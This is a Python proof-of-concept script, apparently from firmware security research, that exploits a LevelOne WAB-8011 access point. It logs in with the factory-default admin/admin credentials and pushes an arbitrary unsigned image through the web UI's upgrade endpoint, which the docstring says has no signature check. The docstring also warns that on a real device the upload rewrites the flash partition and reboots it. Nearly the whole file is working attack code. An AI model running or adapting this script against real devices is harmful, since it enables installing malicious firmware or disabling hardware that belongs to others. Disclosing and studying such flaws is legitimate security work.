#!/usr/bin/env python3
"""PoC: LevelOne WAB-8011 (V1, Build20191219100710) -- upload an unsigned image through the vendor web UI.

usage: poc_web_upload.py --image <file> [--host 127.0.0.1] [--port 18139]
                         [--user admin] [--password admin] [--no-auth]

 1. POST /cgi-bin/login  with "opcode=1&username=<user>&password=<password>" (factory default admin/admin)
    -> {"result":"1","token":"<session token>",...}; result "3" = wrong password
 2. POST /cgi-bin/devmanage?opcode=4&UPGRADE_RESET=0  multipart/form-data, file field "filename"
    (exactly what www/dev_manage_upgrade.html does), Cookie: stork=<token>
    -> {"result":"0","lanip":"192.168.188.253"} = accepted: the file is stored as /tmp/upgrade_sw.bin and
       "/var/upgrade-app /tmp/upgrade_sw.bin <reset>" (usr/sbin/sysupgrade.sh -> /sbin/sysupgrade -> mtd
       write - firmware) is started on it. No signature, vendor or version check happens anywhere.
    result "-1" = no valid session (use --no-auth to see this).

WARNING: against a real device step 2 rewrites the "firmware" flash partition and reboots it.
Standard library only (tested on the Tsinghua server inside the QEMU network namespace, see poc/emu/).
"""
import argparse
import http.client
import json
import re
import sys

ap = argparse.ArgumentParser()
ap.add_argument("--image", required=True)
ap.add_argument("--host", default="127.0.0.1")
ap.add_argument("--port", type=int, default=18139)
ap.add_argument("--user", default="admin")
ap.add_argument("--password", default="admin")
ap.add_argument("--no-auth", action="store_true", help="upload without logging in (no session cookie)")
a = ap.parse_args()

payload = open(a.image, "rb").read()
boundary = "----PoCB13_19" + "7f3a91c2e5b4"


def post(path, body, ctype, cookie=None):
    c = http.client.HTTPConnection(a.host, a.port, timeout=180)
    h = {"Content-Type": ctype}
    if cookie:
        h["Cookie"] = cookie
    status = "no response"
    try:
        # A request without a valid session is answered at once and the socket is closed without
        # reading the body, so sending a large body may raise BrokenPipe/ConnectionReset.
        c.request("POST", path, body=body, headers=h)
    except (BrokenPipeError, ConnectionResetError):
        pass
    try:
        r = c.getresponse()
        data = r.read().decode("latin-1")
        status = "%s %s" % (r.status, r.reason)
    except (http.client.HTTPException, OSError) as e:
        data = "(no response: %r)" % (e,)
    c.close()
    print("POST %s\n>> %s\n<< %s\n<< %s\n" % (path, ctype.split(";")[0], status, data.replace("\t", " ").strip()))
    return data


token = None
if not a.no_auth:
    d = post("/cgi-bin/login", "opcode=1&username=%s&password=%s" % (a.user, a.password),
             "application/x-www-form-urlencoded")
    m = re.search(r'"token":\s*"([0-9A-Za-z]+)"', d)
    token = m.group(1) if m else None
    if not token:
        print("login failed (result != 1), nothing uploaded")
        sys.exit(2)

body = (("--%s\r\nContent-Disposition: form-data; name=\"filename\"; filename=\"%s\"\r\n"
         "Content-Type: application/octet-stream\r\n\r\n" % (boundary, a.image.split("/")[-1])).encode()
        + payload + ("\r\n--%s--\r\n" % boundary).encode())
d = post("/cgi-bin/devmanage?opcode=4&UPGRADE_RESET=0", body, "multipart/form-data; boundary=" + boundary,
         cookie=("stork=" + token) if token else None)
res = re.search(r'"result":\s*"(-?\d+)"', d)
print("RESULT: upload %s" % {"0": "ACCEPTED", "-1": "REJECTED (no valid session)"}.get(res.group(1) if res else "", "?"))
